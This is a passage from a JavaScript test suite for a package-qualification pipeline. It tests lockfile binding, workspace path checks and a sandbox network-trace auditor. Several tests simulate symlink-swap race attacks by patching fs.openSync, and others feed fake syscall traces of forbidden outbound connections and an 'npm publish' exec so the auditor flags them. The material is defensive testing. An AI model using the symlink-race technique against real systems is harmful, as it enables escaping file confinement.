      Buffer.concat([Buffer.from('prefix'), controlled, Buffer.from('suffix')]),
    );
    const excludedAudit = auditGeneratedEvidence({
      root: evidenceRoot,
      controlledDigestIndexPath: digestIndexPath,
      excludedFiles: [excludedLeak],
    });
    assert.deepEqual(excludedAudit.excludedFiles, [excludedLeak]);
    fs.rmSync(excludedLeak);
    fs.writeFileSync(
      path.join(evidenceRoot, 'leak.bin'),
      Buffer.concat([Buffer.from('prefix'), controlled, Buffer.from('suffix')]),
    );
    assert.throws(
      () => auditGeneratedEvidence({ root: evidenceRoot, controlledDigestIndexPath: digestIndexPath }),
      /generated evidence leak audit found 1 prohibited match/,
    );
  } finally {
    fs.rmSync(root, { force: true, recursive: true });
  }
});

test('package-manager-generated npm and Bun locks bind the exact candidate', () => {
  const fixture = createFinalCandidateFixture();
  const projectRoot = path.join(fixture.root, 'generated-lock-consumer');
  try {
    fs.mkdirSync(projectRoot);
    fs.writeFileSync(
      path.join(projectRoot, 'package.json'),
      canonicalJson({
        dependencies: { '@axonflux/cdr3po-wasm': `file:${fixture.candidatePath}` },
        name: 'cdr3po-generated-lock-consumer',
        private: true,
        version: '1.4.0',
      }),
    );
    const binding = verifyFinalCandidateBinding(fixture);
    const contract = distributionExecutionContract(path.join(fixture.root, 'evidence'));
    const npmBootstrap = spawnSync(
      contract.executables.node,
      [
        contract.executables.npmCli,
        'install',
        '--package-lock-only',
        '--ignore-scripts',
        '--no-audit',
        '--no-fund',
        '--offline',
      ],
      { cwd: projectRoot, encoding: 'utf8', env: { LC_ALL: 'C', TZ: 'UTC' } },
    );
    assert.equal(npmBootstrap.status, 0, npmBootstrap.stderr);
    const npmLock = JSON.parse(fs.readFileSync(path.join(projectRoot, 'package-lock.json'), 'utf8'));
    assert.equal(verifyNpmConsumerLock(npmLock, binding, projectRoot).status, 'passed');
    const cliLock = structuredClone(npmLock);
    cliLock.packages['node_modules/@axonflux/cdr3po'] = cliLock.packages['node_modules/@axonflux/cdr3po-wasm'];
    delete cliLock.packages['node_modules/@axonflux/cdr3po-wasm'];
    assert.throws(() => verifyNpmConsumerLock(cliLock, binding, projectRoot), /npm consumer lock package set drift/);
    fs.rmSync(path.join(projectRoot, 'package-lock.json'));

    const bunBootstrap = spawnSync(
      contract.executables.bun,
      ['install', '--lockfile-only', '--ignore-scripts', '--offline', '--save-text-lockfile'],
      { cwd: projectRoot, encoding: 'utf8', env: { LC_ALL: 'C', TZ: 'UTC' } },
    );
    assert.equal(bunBootstrap.status, 0, bunBootstrap.stderr);
    const bunLock = parseBunConsumerLock(fs.readFileSync(path.join(projectRoot, 'bun.lock')));
    assert.equal(verifyBunConsumerLock(bunLock, binding, projectRoot).status, 'passed');
    const cliResolution = structuredClone(bunLock);
    cliResolution.packages['@axonflux/cdr3po-wasm'][0] = `@axonflux/cdr3po@${fixture.candidatePath}`;
    assert.throws(() => verifyBunConsumerLock(cliResolution, binding, projectRoot), /Bun consumer lock candidate resolution drift/);
    const drifted = structuredClone(bunLock);
    drifted.packages['@axonflux/cdr3po-wasm'][2] = 'sha512-invalid';
    assert.throws(
      () => verifyBunConsumerLock(drifted, binding, projectRoot),
      /Bun consumer lock candidate integrity drift/,
    );
  } finally {
    removeFinalCandidateFixture(fixture.root);
  }
});

test('installed declaration audit enumerates public value and type exports', () => {
  assert.deepEqual(
    publicDeclarationExports([
      'export type { Alpha, Beta as RenamedBeta } from "./types.js";',
      'export { value, type Gamma } from "./values.js";',
      'export interface Delta {}',
      'export type Epsilon = string;',
      'export declare function createThing(): void;',
    ].join('\n')),
    ['Alpha', 'Delta', 'Epsilon', 'Gamma', 'RenamedBeta', 'createThing', 'value'],
  );
});

test('strict installed consumer imports every public value and type export', () => {
  const declarations = {
    '.': fs.readFileSync('npm/dist/index.d.ts', 'utf8'),
    './direct': fs.readFileSync('npm/dist/direct.d.ts', 'utf8'),
    './worker': fs.readFileSync('npm/dist/worker.d.ts', 'utf8'),
  };
  const coverage = assertInstalledTypeConsumerCoverage(installedTypeConsumerSource(), declarations);
  assert.equal(coverage.status, 'passed');
  assert.deepEqual(coverage.imports.map(({ specifier }) => specifier), [
    '@axonflux/cdr3po-wasm', '@axonflux/cdr3po-wasm/direct', '@axonflux/cdr3po-wasm/worker',
  ]);

  const missing = installedTypeConsumerSource().replace('  type AssetId,\n', '');
  assert.throws(
    () => assertInstalledTypeConsumerCoverage(missing, declarations),
    /strict consumer does not import every public declaration export/,
  );
});

test('local workspace measures its directory and requires disjoint, contained inputs and outputs', async () => {
  const parent = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-workspace-paths-'));
  try {
    const root = path.join(parent, 'workspace');
    fs.mkdirSync(root);
    const input = path.join(root, 'input');
    fs.writeFileSync(input, 'fixture input');
    const output = path.join(root, 'evidence');
    const stat = fs.statSync(root, { bigint: true });
    const expected = {
      schema: 'cdr3po.local-qualification-workspace/1', root,
      rootIdentity: { device: String(stat.dev), inode: String(stat.ino) },
    };
    assert.deepEqual(identifyWorkspace(root), expected);
    assert.deepEqual(await checkWorkspacePaths({ input }, { output }, root), expected);
    assertWorkspacePaths(expected, { input, output });
    await recheckWorkspace(expected, { input, output });
    await assert.rejects(checkWorkspacePaths({ input }, { output: input }, root), /overlap/);
    const sibling = path.join(parent, 'workspace-sibling');
    fs.mkdirSync(sibling);
    await assert.rejects(checkWorkspacePaths({ input: sibling }, { output }, root), /workspace/);
    await assert.rejects(checkWorkspacePaths({ input }, { output: sibling }, root), /workspace/);
    assert.deepEqual(fs.readdirSync(root), ['input']);
  } finally {
    removeFinalCandidateFixture(parent);
  }
});

test('workspace checks reject a symlinked root, a late descendant symlink, and a replaced root inode', async () => {
  const parent = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-workspace-recheck-'));
  try {
    const root = path.join(parent, 'workspace');
    fs.mkdirSync(root);
    const link = path.join(parent, 'workspace-link');
    fs.symlinkSync(root, link, 'dir');
    assert.throws(() => identifyWorkspace(link), /symbolic link|symlink|ENOTDIR/i);

    const output = path.join(root, 'results', 'evidence');
    const storage = await checkWorkspacePaths({}, { output }, root);
    fs.symlinkSync(parent, path.dirname(output), 'dir');
    assert.throws(() => assertWorkspacePaths(storage, { output }), /symbolic link|symlink/i);
    await assert.rejects(recheckWorkspace(storage, { output }), /symbolic link|symlink/i);

    fs.renameSync(root, path.join(parent, 'displaced'));
    fs.mkdirSync(root);
    assert.notDeepEqual(identifyWorkspace(root).rootIdentity, storage.rootIdentity);
    await assert.rejects(recheckWorkspace(storage, { output }), /workspace.*(?:changed|drift|identity)/i);
    assert.equal(fs.existsSync(output), false);
  } finally {
    removeFinalCandidateFixture(parent);
  }
});

test('distribution freeze refuses a descendant candidate symlink', async () => {
  const fixture = createFinalCandidateFixture();
  try {
    const run = createDistributionRunFixture(fixture, 'candidate-symlink');
    const outside = path.join(fixture.root, 'outside-candidate-storage');
    fs.mkdirSync(outside);
    fs.symlinkSync(outside, path.join(run.storageRoot, 'candidate'), 'dir');
    await assert.rejects(
      runDistributionQualification(run.options, {
        commandNow: monotonicNow(),
        now: monotonicNow(),
        runBrowser: markedBrowserStub(),
        runProcess: markedProcessStub(),
      }),
      /controlled candidate destination must not contain symbolic links/,
    );
    assert.deepEqual(fs.readdirSync(outside), []);
    assert.equal(fs.existsSync(run.evidenceRoot), false);
  } finally {
    removeFinalCandidateFixture(fixture.root);
  }
});

test('distribution freeze resists candidate-directory symlink replacement', async () => {
  const fixture = createFinalCandidateFixture();
  try {
    const run = createDistributionRunFixture(fixture, 'candidate-symlink-swap');
    const outside = path.join(fixture.root, 'outside-candidate-swap');
    fs.mkdirSync(outside);
    const originalOpenSync = fs.openSync;
    let swapped = false;
    fs.openSync = function swapCandidateDirectory(file, flags, ...rest) {
      if (
        !swapped &&
        typeof file === 'string' &&
        file.endsWith('/candidate') &&
        file.startsWith('/proc/self/fd/') &&
        (flags & fs.constants.O_DIRECTORY) !== 0 &&
        fs.existsSync(path.join(run.storageRoot, 'candidate'))
      ) {
        swapped = true;
        const candidateParent = path.join(run.storageRoot, 'candidate');
        fs.renameSync(candidateParent, `${candidateParent}.original`);
        fs.symlinkSync(outside, candidateParent, 'dir');
      }
      return originalOpenSync.call(fs, file, flags, ...rest);
    };
    try {
      await assert.rejects(
        runDistributionQualification(run.options, {
          commandNow: monotonicNow(),
          now: monotonicNow(),
          runBrowser: markedBrowserStub(),
          runProcess: markedProcessStub(),
        }),
        /(?:controlled candidate destination|ENOTDIR|symbolic link)/,
      );
    } finally {
      fs.openSync = originalOpenSync;
    }
    assert.equal(swapped, true);
    assert.deepEqual(fs.readdirSync(outside), []);
    assert.equal(fs.existsSync(run.evidenceRoot), false);
  } finally {
    removeFinalCandidateFixture(fixture.root);
  }
});

test('immutable evidence traversal rejects a directory swapped for a symlink', () => {
  const root = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-immutable-swap-'));
  const child = path.join(root, 'child');
  const outside = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-immutable-swap-outside-'));
  fs.mkdirSync(child);
  fs.writeFileSync(path.join(child, 'inside.json'), '{}\n');
  fs.writeFileSync(path.join(outside, 'outside.json'), '{}\n', { mode: 0o600 });
  const originalOpenSync = fs.openSync;
  let swapped = false;
  fs.openSync = function swapImmutableDirectory(file, flags, ...rest) {
    if (
      !swapped &&
      typeof file === 'string' &&
      file.startsWith('/proc/self/fd/') &&
      file.endsWith('/child') &&
      (flags & fs.constants.O_DIRECTORY) !== 0
    ) {
      swapped = true;
      fs.renameSync(child, `${child}.original`);
      fs.symlinkSync(outside, child, 'dir');
    }
    return originalOpenSync.call(fs, file, flags, ...rest);
  };
  try {
    assert.throws(() => makeImmutableTree(root), /(?:symbolic link|ENOTDIR)/);
    assert.equal(swapped, true);
    assert.equal(fs.statSync(path.join(outside, 'outside.json')).mode & 0o777, 0o600);
  } finally {
    fs.openSync = originalOpenSync;
    fs.rmSync(root, { force: true, recursive: true });
    fs.rmSync(outside, { force: true, recursive: true });
  }
});

test('immutable evidence verification rejects a directory swapped for a symlink', async () => {
  const fixture = createFinalCandidateFixture();
  let run;
  let displacedAudits;
  try {
    run = createDistributionRunFixture(fixture, 'immutable-verification-swap');
    const outside = path.join(fixture.root, 'outside-immutable-verification');
    fs.mkdirSync(outside);
    fs.writeFileSync(path.join(outside, 'sentinel'), 'outside\n', { mode: 0o600 });
    const originalOpenSync = fs.openSync;
    let verifyingPublishedTree = false;
    let swapped = false;
    fs.openSync = function swapImmutableVerificationDirectory(file, flags, ...rest) {
      if (
        verifyingPublishedTree &&
        !swapped &&
        typeof file === 'string' &&
        file.startsWith('/proc/self/fd/') &&
        file.endsWith('/audits') &&
        fs.readlinkSync(path.dirname(file)) === run.evidenceRoot &&
        (flags & fs.constants.O_DIRECTORY) !== 0
      ) {
        swapped = true;
        const audits = path.join(run.evidenceRoot, 'audits');
        displacedAudits = `${audits}.original`;
        makeTestTreeWritable(run.evidenceRoot);
        fs.renameSync(audits, displacedAudits);
        fs.symlinkSync(outside, audits, 'dir');
      }
      return originalOpenSync.call(fs, file, flags, ...rest);
    };
    try {
      await assert.rejects(
        runDistributionQualification(run.options, {
          commandNow: monotonicNow(),
          now: monotonicNow(),
          runBrowser: markedBrowserStub(),
          runProcess: markedProcessStub(),
          verifyPublishedEvidence() { verifyingPublishedTree = true; },
        }),
        /(?:immutable evidence|rollback tree|ENOTDIR|symbolic link)/,
      );
    } finally {
      fs.openSync = originalOpenSync;
    }
    assert.equal(swapped, true);
    assert.equal(fs.readFileSync(path.join(outside, 'sentinel'), 'utf8'), 'outside\n');
  } finally {
    if (run && fs.existsSync(path.join(run.evidenceRoot, 'audits')) && fs.lstatSync(path.join(run.evidenceRoot, 'audits')).isSymbolicLink()) {
      fs.unlinkSync(path.join(run.evidenceRoot, 'audits'));
    }
    if (displacedAudits && fs.existsSync(displacedAudits)) {
      makeTestTreeWritable(displacedAudits);
      fs.rmSync(displacedAudits, { force: true, recursive: true });
    }
    makeTestTreeWritable(fixture.root);
    removeFinalCandidateFixture(fixture.root);
  }
});

test('bootstrap re-exec is confined to the main PID; child Node and native counts stay exact', (t) => {
  const root = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-bootstrap-'));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const node = '/run/cdr3po-pinned/qualification/bin/node';
  const native = '/run/cdr3po-pinned/qualification/bin/native';
  const exec = (file) => `execve("${file}", [...], 0x0) = 0`;
  const fork = (pid) => `fork() = ${pid}`;
  function audit(main, ...children) {
    const prefix = path.join(fs.mkdtempSync(path.join(root, 'run-')), 'trace');
    const trace = (pid, lines) => fs.writeFileSync(`${prefix}.${pid}`, lines.join('\n'));
    trace(100, [exec('/usr/bin/bwrap'), fork(101)]);
    trace(101, [...main.map(exec), ...children.map((_, i) => fork(102 + i))]);
    children.forEach((executables, i) => trace(102 + i, executables.map(exec)));
    return auditNetworkTrace(prefix, {
      bootstrapReexec: node, expectedExecutableCounts: { [node]: 4, [native]: 1 },
    });
  }

  const startup = [node, node];
  assert.equal(audit(startup, [node], [node], [native]).runtimeExecCount, 5);
  assert.throws(() => audit(startup, [node], [node]), /executable path or count drift/);
  assert.throws(() => audit(startup, [node], [node], [node], [native]), /executable path or count drift/);
  assert.throws(() => audit(startup, [node, node], [native]), /distinct child PID/);
  assert.throws(() => audit([node], [node, node], [node], [native]), /bootstrap re-exec drift/);
});

test('network trace audit requires runtime descendant evidence and rejects forbidden sockets', () => {
  const root = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-network-trace-'));
  try {
    const prefix = path.join(root, 'trace');
    fs.writeFileSync(
      `${prefix}.100`,
      'execve("/usr/bin/bwrap", ["bwrap"], 0x0) = 0\nclone(child_stack=NULL, flags=SIGCHLD) = 101\n',
    );
    fs.writeFileSync(
      `${prefix}.101`,
      'execve("/bin/true", ["true"], 0x0) = 0\nsocket(AF_INET, SOCK_STREAM, IPPROTO_IP) = 3\nconnect(3, {sa_family=AF_INET, sin_port=htons(1), sin_addr=inet_addr("127.0.0.1")}, 16) = 0\n',
    );
    const passed = auditNetworkTrace(prefix);
    assert.equal(passed.descendantProcessTraceCount, 1);
    assert.equal(passed.nonemptyDescendantTraceCount, 1);
    assert.equal(passed.runtimeExecCount, 1);

    fs.writeFileSync(`${prefix}.101`, '+++ exited with 0 +++\n');
    assert.throws(() => auditNetworkTrace(prefix), /no nonempty descendant process evidence/);

    fs.writeFileSync(
      `${prefix}.101`,
      [
        'execve("/bin/true", ["true"], 0x0) = 0',
        'connect(3, {sa_family=AF_INET, sin_port=htons(443), sin_addr=inet_addr("8.8.8.8")}, 16) = -1 ENETUNREACH (Network is unreachable)',
        'connect(4, {sa_family=AF_INET6, sin6_port=htons(443), sin6_flowinfo=htonl(0), inet_pton(AF_INET6, "2001:4860:4860::8888", &sin6_addr), sin6_scope_id=0}, 28) = -1 ENETUNREACH (Network is unreachable)',
      ].join('\n'),
    );
    const blockedExternalProbe = auditNetworkTrace(prefix);
    assert.equal(blockedExternalProbe.internetSocketCount, 0);
    assert.deepEqual(blockedExternalProbe.violations, []);

    fs.writeFileSync(
      `${prefix}.101`,
      [
        'execve("/bin/true", ["true"], 0x0) = 0',
        'bind(3, {sa_family=AF_INET, sin_port=htons(22289), sin_addr=inet_addr("0.0.0.0")}, 16) = 0',
        'connect(3, {sa_family=AF_INET, sin_port=htons(53), sin_addr=inet_addr("127.0.0.1")}, 16) = 0',
      ].join('\n'),
    );
    const localDnsProbe = auditNetworkTrace(prefix);
    assert.equal(localDnsProbe.internetSocketCount, 1);
    assert.deepEqual(localDnsProbe.violations, []);
    assert.equal(passed.runtimeTraceCount, 1);
    assert.ok(passed.processSyscallCount > 0);
    assert.ok(passed.runtimeProcessSyscallCount > 0);
    assert.ok(passed.traceFiles.every((trace) => trace.bytes > 0));
    assert.deepEqual(passed.executedArgv, [['true']]);

    fs.writeFileSync(
      `${prefix}.101`,
      [
        'socket(AF_UNIX, SOCK_DGRAM|SOCK_CLOEXEC, 0) = 3',
        'socket(AF_NETLINK, SOCK_RAW|SOCK_CLOEXEC, NETLINK_ROUTE) = 4',
        'execve("/bin/true", ["true"], 0x0) = 0',
        'getsockname(0, {sa_family=AF_UNIX}, [128 => 2]) = 0',
        'socket(AF_INET, SOCK_STREAM, IPPROTO_IP) = 3',
        '',
      ].join('\n'),
    );
    assert.deepEqual(auditNetworkTrace(prefix).families, ['AF_INET']);

    fs.writeFileSync(
      `${prefix}.101`,
      [
        'execve("/bin/true", ["true"], 0x0) = 0',
        'socket(AF_UNIX, SOCK_STREAM|SOCK_CLOEXEC|SOCK_NONBLOCK, 0) = 3',
        'connect(3, {sa_family=AF_UNIX, sun_path="/var/run/nscd/socket"}, 110) = -1 ENOENT (No such file or directory)',
        'socketpair(AF_UNIX, SOCK_STREAM, 0, [3, 4]) = 0',
        '',
      ].join('\n'),
    );
    const failedNssProbe = auditNetworkTrace(prefix);
    assert.deepEqual(failedNssProbe.families, ['AF_UNIX']);
    const retainedRoot = path.join(root, 'retained-nss-probe');
    const retained = retainNetworkTraceFiles(prefix, retainedRoot);
    validateNetworkConfinementEvidence(
      {
        ...failedNssProbe,
        retainedTraces: retained,
      },
      'real npm-style failed NSS probe',
    );

    const privateRuntimeRoot = path.join(root, 'private-runtime');
    fs.mkdirSync(privateRuntimeRoot);
    fs.writeFileSync(
      `${prefix}.101`,
      [
        'execve("/bin/true", ["true"], 0x0) = 0',
        `bind(3, {sa_family=AF_UNIX, sun_path="${privateRuntimeRoot}/SingletonSocket"}, 110) = 0`,
        'listen(3, 5) = 0',
        '',
      ].join('\n'),
    );
    const privateRuntimeSocket = auditNetworkTrace(prefix, {
      writablePaths: [privateRuntimeRoot],
      privateRuntimePaths: [privateRuntimeRoot],
    });
    assert.deepEqual(privateRuntimeSocket.families, ['AF_UNIX']);
    assert.deepEqual(privateRuntimeSocket.violations, []);

    fs.writeFileSync(
      `${prefix}.101`,
      'execve("/bin/true", ["true"], 0x0) = 0\nbind(3, {sa_family=AF_UNIX, sun_path="/host/socket"}, 110) = 0\n',
    );
    assert.throws(
      () => auditNetworkTrace(prefix, {
        writablePaths: [privateRuntimeRoot],
        privateRuntimePaths: [privateRuntimeRoot],
      }),
      /runtime network audit found 1 violation/,
    );

    fs.writeFileSync(
      `${prefix}.101`,
      'execve("/bin/true", ["true"], 0x0) = 0\nconnect(3, {sa_family=AF_UNIX, sun_path="/host/socket"}, 110) = 0\n',
    );
    assert.throws(() => auditNetworkTrace(prefix), /runtime network audit found 1 violation/);

    fs.writeFileSync(
      `${prefix}.101`,
      'execve("/usr/bin/npm", ["npm", "publish"], 0x0) = 0\nsocket(AF_INET, SOCK_STREAM, IPPROTO_IP) = 3\n',
    );
    assert.throws(() => auditNetworkTrace(prefix), /runtime process audit found 1 violation/);

    fs.writeFileSync(
      `${prefix}.101`,
      'execve("/bin/true", ["true"], 0x0) = -1 ENOENT (No such file or directory)\nsocket(AF_INET, SOCK_STREAM, IPPROTO_IP) = 3\n',
    );
    assert.throws(() => auditNetworkTrace(prefix), /no runtime exec evidence/);

    fs.writeFileSync(
      `${prefix}.102`,
      'execve("/usr/bin/bwrap", ["bwrap"], 0x0) = 0\n',
    );
    assert.throws(() => auditNetworkTrace(prefix), /exactly one bubblewrap process/);
    fs.rmSync(`${prefix}.102`);

    fs.writeFileSync(`${prefix}.101`, 'socket(AF_INET, SOCK_STREAM, IPPROTO_IP) = 3\n');
    assert.throws(() => auditNetworkTrace(prefix), /no runtime exec evidence/);

    fs.writeFileSync(
      `${prefix}.101`,
      'execve("/bin/true", ["true"], 0x0) = 0\nbind(3, {sa_family=AF_UNIX, sun_path="/host/socket"}, 110) = 0\n',
    );
    assert.throws(() => auditNetworkTrace(prefix), /runtime network audit found 1 violation/);

    fs.writeFileSync(
      `${prefix}.101`,
      'execve("/bin/true", ["true"], 0x0) = 0\nconnect(3, {sa_family=AF_INET, sin_port=htons(443), sin_addr=inet_addr("203.0.113.7")}, 16) = 0\n',
    );
    assert.throws(() => auditNetworkTrace(prefix), /runtime network audit found 1 violation/);

    fs.writeFileSync(
      `${prefix}.101`,
      'execve("/bin/true", ["true"], 0x0) = 0\nconnect(3, {sa_family=AF_INET6, sin6_port=htons(443), sin6_flowinfo=htonl(0), inet_pton(AF_INET6, "2001:db8::7", &sin6_addr), sin6_scope_id=0}, 28) = 0\n',
    );
    assert.throws(() => auditNetworkTrace(prefix), /runtime network audit found 1 violation/);

    fs.writeFileSync(`${prefix}.101`, '');
    assert.throws(
      () => auditNetworkTrace(prefix),
      /no nonempty descendant process evidence/,
    );
  } finally {
    fs.rmSync(root, { force: true, recursive: true });
  }
});

test('network trace paths stay inside controlled staging and are cleaned after confinement', () => {
  const writable = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-network-writable-'));
  const traceRoot = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-network-evidence-'));
  const tracePrefix = createNetworkTracePrefix(traceRoot);
  const traceDirectory = path.dirname(tracePrefix);
  try {
    assert.throws(
      () => networkConfinementCommand('/bin/true', [], {
        tracePrefix: path.join(writable, 'trace'),
        writablePaths: [writable],
      }),
      /network trace must be outside writable confinement paths/,
    );
    const confinement = networkConfinementCommand('/bin/true', [], {
      tracePrefix,
      writablePaths: [writable],
    });
    assert.equal(confinement.tracePrefix, tracePrefix);
    assert.ok(path.relative(writable, tracePrefix).startsWith('..'));
    assert.equal(path.relative(traceRoot, tracePrefix).startsWith('..'), false);
  } finally {
    removeNetworkTraceFiles(tracePrefix);
    fs.rmSync(writable, { force: true, recursive: true });
    fs.rmSync(traceRoot, { force: true, recursive: true });
  }
  assert.equal(fs.existsSync(traceDirectory), false);
});

test('network trace audit derives monitored file reads from successful file syscalls', () => {
  const root = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-network-file-read-'));
  const referencePath = path.join(root, 'installed/references/human-bcr@1.fa.gz');
  try {
    const prefix = path.join(root, 'trace');
    fs.writeFileSync(
      `${prefix}.100`,
      'execve("/usr/bin/bwrap", ["bwrap"], 0x0) = 0\nclone(child_stack=NULL, flags=SIGCHLD) = 101\n',
    );
    fs.writeFileSync(
      `${prefix}.101`,
      [
        'execve("/bin/true", ["true"], 0x0) = 0',
        `openat(AT_FDCWD, ${JSON.stringify(referencePath)}, O_RDONLY|O_CLOEXEC) = 3`,
        '',
      ].join('\n'),
    );
    const audit = auditNetworkTrace(prefix, {
      monitoredFileReads: [{ id: 'references/human-bcr@1.fa.gz', path: referencePath }],
    });
    assert.deepEqual(audit.monitoredFileReads, {
      schema: 'cdr3po.monitored-file-reads/1',
      total: 1,
      files: [{ id: 'references/human-bcr@1.fa.gz', reads: 1 }],
    });
  } finally {
    fs.rmSync(root, { force: true, recursive: true });
  }
});

test('network confinement runs the pinned Node executable with its environment libraries', () => {
  const root = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-network-node-'));
  const work = path.join(root, 'work');
  fs.mkdirSync(work);
  const tracePrefix = createNetworkTracePrefix(root);
  try {
    const environmentRoot = path.resolve('.pixi/envs/default');
    const nodePath = path.join(environmentRoot, 'bin/node');
    const { confined, result } = runNetworkConfinement(nodePath, ['--version'], {
      tracePrefix,
      readablePaths: [environmentRoot],
      writablePaths: [work],
      cwd: work,
      env: { LC_ALL: 'C', TZ: 'UTC' },
      timeout: 30_000,
    });
    assert.equal(confined.command, '/proc/self/fd/3');
    assert.equal(confined.bubblewrapExec, '/proc/self/fd/4');
    assert.equal(result.status, 0, result.stderr);
    assert.match(result.stdout.toString('utf8'), /^v\d+\.\d+\.\d+\s*$/u);
    const audit = auditNetworkTrace(tracePrefix, { bubblewrapExec: confined.bubblewrapExec });
    assert.ok(audit.executedArgv.some((argv) => argv[0] === nodePath));
  } finally {
    removeNetworkTraceFiles(tracePrefix);
    fs.rmSync(root, { force: true, recursive: true });
  }
});

test('descriptor-bound executable ignores pathname substitution before spawn', () => {
  const root = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-pinned-substitution-'));
  const work = path.join(root, 'work');
  const executablePath = path.join(root, 'tool');
  const replacementPath = path.join(root, 'replacement');
  const tracePrefix = createNetworkTracePrefix(root);
  fs.mkdirSync(work);
  fs.copyFileSync('/bin/true', executablePath);
  fs.copyFileSync('/bin/false', replacementPath);
  fs.chmodSync(executablePath, 0o700);
  fs.chmodSync(replacementPath, 0o700);
  const descriptor = fs.openSync(executablePath, fs.constants.O_RDONLY | fs.constants.O_NOFOLLOW);
  try {
    const pinnedPath = '/run/cdr3po-pinned/substitution/tool';
    const { confined, result } = runNetworkConfinement(
      pinnedPath,
      [],
      {
        cwd: work,
        env: { LC_ALL: 'C', TZ: 'UTC' },
        maxBuffer: 1024 * 1024,
        timeout: 30_000,
        inheritedFileDescriptors: [descriptor],
        tracePrefix,
        writablePaths: [work],
        inheritedFileBinds: [{ fd: 3, path: pinnedPath }],
        beforeSpawn() {
          fs.renameSync(executablePath, `${executablePath}.opened`);
          fs.renameSync(replacementPath, executablePath);
        },
      },
    );
    assert.equal(result.status, 0, Buffer.from(result.stderr ?? []).toString('utf8'));
    assert.ok(confined.args.includes(pinnedPath));
  } finally {
    fs.closeSync(descriptor);
    removeNetworkTraceFiles(tracePrefix);
    fs.rmSync(root, { force: true, recursive: true });
  }
});

test('distribution pinned runtime rewrites requested symlink aliases without exposing source paths', () => {
  const nodeAlias = path.resolve('.pixi/envs/default/bin/node');
  const npmAlias = path.resolve('.pixi/envs/default/lib/node_modules/npm/bin/npm-cli.js');
  const nodePath = fs.realpathSync.native(nodeAlias);
  const npmPath = fs.realpathSync.native(npmAlias);
  const nodeDescriptor = fs.openSync(nodePath, fs.constants.O_RDONLY | fs.constants.O_NOFOLLOW);
  const npmDescriptor = fs.openSync(npmPath, fs.constants.O_RDONLY | fs.constants.O_NOFOLLOW);
  try {
    const runtime = preparePinnedRuntime(
      [
        {
          descriptor: nodeDescriptor,
          environmentRoot: path.dirname(path.dirname(nodePath)),
          kind: 'node',
          path: nodePath,
          sourcePaths: [nodeAlias],
        },
        {
          descriptor: npmDescriptor,
          environmentRoot: path.dirname(path.dirname(path.dirname(path.dirname(npmPath)))),
          kind: 'npm',
          path: npmPath,
          sourcePaths: [npmAlias],
        },
      ],
      nodeAlias,
      [npmAlias, '--version'],
    );
    assert.match(runtime.command, /^\/run\/cdr3po-pinned\/node-/u);
    assert.match(runtime.args[0], /^\/run\/cdr3po-pinned\/npm-/u);
    assert.equal(runtime.command.includes(nodeAlias), false);
    assert.equal(runtime.args[0].includes(npmAlias), false);
  } finally {
    fs.closeSync(nodeDescriptor);
    fs.closeSync(npmDescriptor);
  }
});

test('distribution private runtime executes pinned Node, npm, Bun, and TypeScript without source aliases', () => {
  const root = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-private-runtime-probe-'));
  const work = path.join(root, 'work');
  fs.mkdirSync(work);
  const environmentAlias = path.resolve('.pixi/envs/default');
  const environmentRoot = fs.realpathSync.native(environmentAlias);
  const tools = [
    {
      kind: 'node',
      requestedPath: path.join(environmentAlias, 'bin/node'),
      args: ['--version'],
      version: /^v\d+/u,
    },
    {
      kind: 'npm',
      requestedPath: path.join(environmentAlias, 'lib/node_modules/npm/bin/npm-cli.js'),
      commandPath: path.join(environmentAlias, 'bin/node'),
      args: ['--version'],
      version: /^\d+\.\d+\.\d+/u,
    },
    {
      kind: 'bun',
      requestedPath: path.join(environmentAlias, 'bin/bun'),
      args: ['--version'],
      version: /^\d+\.\d+\.\d+/u,
    },
    {
      kind: 'typescript',
      requestedPath: path.join(environmentAlias, 'lib/node_modules/typescript/bin/tsc'),
      commandPath: path.join(environmentAlias, 'bin/node'),
      args: ['--version'],
      version: /^Version \d+\.\d+\.\d+/u,
    },
  ];
  try {
    for (const tool of tools) {
      const commandAlias = tool.commandPath ?? tool.requestedPath;
      const commandPath = fs.realpathSync.native(commandAlias);
      const subjectPath = fs.realpathSync.native(tool.requestedPath);
      const opened = [];
      try {
        const commandDescriptor = fs.openSync(commandPath, fs.constants.O_RDONLY | fs.constants.O_NOFOLLOW);
        opened.push(commandDescriptor);
        const pinnedFiles = [{
          descriptor: commandDescriptor,
          environmentRoot,
          kind: commandAlias.endsWith('/bun') ? 'bun' : 'node',
          path: commandPath,
          sourcePaths: [commandAlias],
        }];
        if (subjectPath !== commandPath) {
          const subjectDescriptor = fs.openSync(subjectPath, fs.constants.O_RDONLY | fs.constants.O_NOFOLLOW);
          opened.push(subjectDescriptor);
          pinnedFiles.push({
            descriptor: subjectDescriptor,
            environmentRoot,
            kind: tool.kind,
            path: subjectPath,
            sourcePaths: [tool.requestedPath],
          });
        }
        const originalArgs = subjectPath === commandPath
          ? tool.args
          : [tool.requestedPath, ...tool.args];
        const runtime = preparePinnedRuntime(pinnedFiles, commandAlias, originalArgs);
        const tracePrefix = createNetworkTracePrefix(root);
        try {
          const { confined, result } = runNetworkConfinement(runtime.command, runtime.args, {
            cwd: work,
            env: runtime.environment,
            maxBuffer: 1024 * 1024,
            timeout: 30_000,
            inheritedFileDescriptors: runtime.descriptors,
            tracePrefix,
            writablePaths: [work],
            inheritedFileBinds: runtime.binds,
            pinnedRuntimeMounts: runtime.mounts,
            environment: runtime.runtimeEnvironment,
          });
          assert.equal(result.status, 0, Buffer.from(result.stderr ?? []).toString('utf8'));
          assert.match(Buffer.from(result.stdout ?? []).toString('utf8').trim(), tool.version);
          assert.equal(confined.readablePaths.includes(environmentAlias), false);
          assert.equal(confined.readablePaths.includes(environmentRoot), false);
          const audit = auditNetworkTrace(tracePrefix, {
            bubblewrapExec: confined.bubblewrapExec,
